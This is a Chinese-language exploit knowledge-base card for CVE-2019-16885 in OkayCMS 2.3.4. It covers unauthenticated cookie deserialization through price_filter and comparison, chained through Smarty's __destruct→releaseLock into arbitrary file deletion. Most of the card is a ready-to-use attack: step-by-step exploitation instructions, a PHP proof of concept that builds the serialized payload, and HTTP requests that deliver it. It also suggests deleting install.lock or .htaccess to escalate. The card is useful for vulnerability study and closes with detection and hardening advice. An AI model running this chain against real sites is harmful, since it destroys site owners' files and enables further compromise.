---
id: web-php-deserialization-okaycms-cookie-smarty-release-lock-file-delete
title: OkayCMS 2.3.4 未授权 Cookie 反序列化（CVE-2019-16885）：price_filter/comparison 入口经 Smarty __destruct→releaseLock 删除任意文件
type: scenario
domain: web
path: web/php/deserialization
technique: okaycms-cookie-unserialize-smarty-release-lock-arbitrary-file-delete
tags:
- php
- deserialization
- pop-chain
- smarty
- cms
- cookie
- unauthenticated
- file-delete
- unlink
- cve-2019-16885
cve:
- CVE-2019-16885
severity: high
confidence: high
affected_versions: OkayCMS 2.3.4
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: verifier-V1236
  verified_at: '2026-12-14T09:11:29+08:00'
  notes: 已对照原文与全部23张图核对：图01/03 ProductsView.php:516 price_filter unserialize、图04-06 api/Comparison.php get_comparison/add_item/delete_item 三处 comparison unserialize、图07 ajax/comparison.php 按 action 分发无鉴权、图08-09 Postman 传 test 断点命中，均与卡片一致；图10-23 Smarty-3.1.19-dev 的 Smarty_Internal_Template::__destruct→cached->handler->releaseLock→@unlink(cached->lock_id)、Smarty/Smarty_Template_Cached 类型约束与 cache_locking/is_locked/handler/lock_id 构造条件（完整链见图23）均与卡内对象图一致；affected_versions 与原文“OKAYCMS v2.3.4”一致；CVE-2019-16885 与原文标题一致。原文仅证明任意文件删除，卡片按此边界表述。未验证点：未本地复现，未验证删除 install.lock 后的进一步利用。
url: /docs/web/php/deserialization/web-php-deserialization-okaycms-cookie-smarty-release-lock-file-delete/
draft: false
kb_aliases:
- OkayCMS 反序列化
- CVE-2019-16885
- Smarty releaseLock POP 链
- price_filter 反序列化
- comparison Cookie 反序列化
- Smarty 任意文件删除
---

## 一句话结论

OkayCMS 2.3.4 在商品页 `ProductsView::fetch` 与 `api/Comparison.php` 的多处接口中，把 Cookie 里的 `price_filter`/`comparison` 参数直接 `unserialize()` 且这些入口不要求登录；由于 CMS 内置 Smarty 3.1.19，攻击者可构造 `Smarty_Internal_Template` 对象，在请求结束触发 `__destruct` 调用 `Smarty_Internal_CacheResource_File::releaseLock()`，最终 `@unlink($cached->lock_id)` 删除 Web 进程有权限的任意文件（CVE-2019-16885）。

## 原理

- **未授权反序列化入口**：`view/ProductsView.php` 的 `fetch()` 中 `if (isset($_COOKIE['price_filter'])) { $price_filter = unserialize($_COOKIE['price_filter']); }`，该方法不做身份校验；`api/Comparison.php` 的 `get_comparison`/`add_item`/`delete_item` 同样对 `$_COOKIE['comparison']` 直接 `unserialize()`，且 `ajax/comparison.php` 仅按 `action` 参数分发、无鉴权，前台任意请求即可触达。
- **`unserialize` 即构造对象图**：PHP 反序列化按序列化串还原对象及属性，不执行 `__construct()`，属性值完全由攻击者指定；请求结束时对象析构触发 `__destruct()`，因此魔术方法成为链的入口。
- **Smarty 内置链**：`Smarty_Internal_Template::__destruct()` 判断 `$this->smarty->cache_locking && isset($this->cached) && $this->cached->is_locked` 成立后，调用 `$this->cached->handler->releaseLock($this->smarty, $this->cached)`；`Smarty_Internal_CacheResource_File::releaseLock()` 的方法体是 `$cached->is_locked = false; @unlink($cached->lock_id);`——`lock_id` 即被删除的路径，`@` 抑制报错。
- **类型约束带来的构造要求**：`releaseLock(Smarty $smarty, Smarty_Template_Cached $cached)` 在 PHP 5+ 会对实参做强类型检查，必须传入真正的 `Smarty` 与 `Smarty_Template_Cached` 实例，否则调用前即抛致命错误。因为 Smarty 类由 CMS 自带并可自动加载，攻击者在序列化串里使用这些真实类名即可满足约束：`smarty` 为 `Smarty` 实例且 `cache_locking=true`，`cached` 为 `Smarty_Template_Cached` 实例且 `is_locked=true`、`handler` 为 `Smarty_Internal_CacheResource_File` 实例、`lock_id` 为目标文件路径。
- **成立条件链**：反序列化入口可控 + 魔术方法自动触发 + 链上存在可控文件路径的 `unlink`，三者同时满足；删掉 `install.lock`、`.htaccess`、缓存/配置文件后可为进一步攻击（重装、绕过访问控制）铺路。

## 触发条件

- 目标为 OkayCMS 2.3.4（CVE-2019-16885），且使用内置 Smarty 3.1.19（默认）。
- 未登录攻击者可访问商品页或 `ajax/comparison.php`；PHP 允许 `unserialize`，相关类可自动加载。
- 目标文件对 Web 进程用户可删除（Web 根目录、缓存目录、临时目录内的文件通常满足）。
- 若站点在 `unserialize` 处加了 `allowed_classes` 白名单或改用 JSON，则链失效。

## 利用步骤

1. 确认入口：访问商品页并设置 `Cookie: price_filter=test`，或请求 `ajax/comparison.php?action=get_comparison` 并设置 `Cookie: comparison=test`，观察是否进入 `unserialize`（报错/调试断点均可佐证）。
2. 按 Smarty 真实类结构构造对象图：`Smarty_Internal_Template{smarty: Smarty{cache_locking:true}, cached: Smarty_Template_Cached{is_locked:true, lock_id:<目标路径>, handler: Smarty_Internal_CacheResource_File{}}}`。
3. 在本地用同名类 `serialize()` 生成序列化串（类名必须与目标 Smarty 版本一致），URL 编码后放入对应 Cookie。
4. 发送请求；请求结束析构时 `__destruct → handler->releaseLock → @unlink(lock_id)` 执行，目标文件被删除。
5. 以删除 `install.lock`、`.htaccess`、备份/缓存文件等验证，注意仅在授权环境操作。

## PoC

```php
<?php
// 本地按 Smarty 3.1.19 的类名/属性构造，生成后 URL 编码放入 Cookie
class Smarty { public $cache_locking = true; }
class Smarty_Internal_CacheResource_File {}
class Smarty_Template_Cached {
    public $handler;
    public $is_locked = true;
    public $lock_id = '/var/www/okaycms/111.txt'; // 目标绝对路径
    public function __construct() { $this->handler = new Smarty_Internal_CacheResource_File(); }
}
class Smarty_Internal_Template {
    public $smarty;
    public $cached;
    public function __construct() {
        $this->smarty = new Smarty();
        $this->cached = new Smarty_Template_Cached();
    }
}
echo urlencode(serialize(new Smarty_Internal_Template()));
```

```http
GET /okaycms/en/catalog/<product>/sort-price HTTP/1.1
Host: target
Cookie: price_filter=<urlencode(serialize(...))>
```

```http
GET /okaycms/ajax/comparison.php?action=get_comparison HTTP/1.1
Host: target
Cookie: comparison=<urlencode(serialize(...))>
```

## 变体与关联

- 入口变体：`price_filter`（商品列表页）与 `comparison`（比较列表 ajax 的 get/add/delete 三个 action）是同一反序列化缺陷的多个入口；凡是对 Cookie/参数直接 `unserialize` 的 CMS 都可能复用类似链。
- 链变体：若 Smarty 版本或加载路径不同，可换用其它带 `unlink`/`file_put_contents` 等 sink 的魔术方法链；本链的关键是 `__destruct` 自动触发 + 类型约束可满足。
- 关联：[[web-php-deserialization-pop-tostring-samename-method-unlink-file-delete]]（另一条 `__toString`→同名方法→`unlink` 的任意文件删除链，机制不同）；其它 Cookie/参数可控的 PHP 反序列化入口见同目录卡片。
- 边界：本卡只证明任意文件删除；若配合删除 `install.lock` 触发重装、删除安全配置等可进一步放大，需按目标实际业务验证。

## 检测与防御

- 检测：请求 Cookie 中出现 `O:` 序列化对象（尤其 `Smarty_Internal_Template`、`Smarty_Template_Cached` 类名）；商品页/`ajax/comparison.php` 请求携带异常超长 Cookie；监控 Web 根目录下 `install.lock`、`.htaccess`、配置文件被删除。
- 防御：禁止对用户输入直接 `unserialize`，改用 JSON；确需反序列化时使用 `unserialize($data, ['allowed_classes' => false])` 或签名校验；升级 OkayCMS/Smarty 到修复版本。
- 加固：Web 进程对关键文件最小化写/删权限；对 Web 目录做文件完整性监控；WAF 对 Cookie 中的 PHP 序列化特征做拦截。
